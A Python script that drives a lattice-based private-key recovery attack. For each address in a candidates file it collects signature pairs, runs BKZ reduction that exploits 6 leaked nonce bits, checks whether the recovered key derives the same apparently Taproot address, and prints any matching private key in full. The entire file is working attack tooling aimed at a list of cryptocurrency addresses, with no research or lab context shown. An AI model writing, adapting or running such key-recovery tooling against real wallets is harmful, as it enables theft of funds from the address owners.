import json, sys, importlib.util, random

spec = importlib.util.spec_from_file_location("rec", "recover.py")
rec = importlib.util.module_from_spec(spec)
spec.loader.exec_module(rec)

cands = json.load(open("candidates.json"))
for c in cands:
    addr = c["addr"] if isinstance(c, dict) else c
    print("=== DIAG", addr, flush=True)
    rows = rec.collect_pairs(addr)
    pairs = [(r[0], r[1]) for r in rows]
    print("pairs", len(pairs), flush=True)
    seen = set()
    for m in (64, 80, 96, len(pairs)):
        if m > len(pairs) or m in seen:
            continue
        seen.add(m)
        sub = pairs[:m]
        sh = sub[:]
        random.Random(113).shuffle(sh)
        for bkz in (30, 40):
            res = rec.recover_private_key(sh, bits=6, lsb=True, bkz_block=bkz, bkz_loops=8)
            if res:
                key = res[0]
                der = rec.rawtr_address(key)
                print("RES m=%d bkz=%d match=%s key=%064x" % (m, bkz, der == addr, key), flush=True)
                if der == addr:
                    print("KEY_FOUND", addr, "%064x" % key, flush=True)
            else:
                print("res none m=%d bkz=%d" % (m, bkz), flush=True)
print("DIAG_DONE", flush=True)
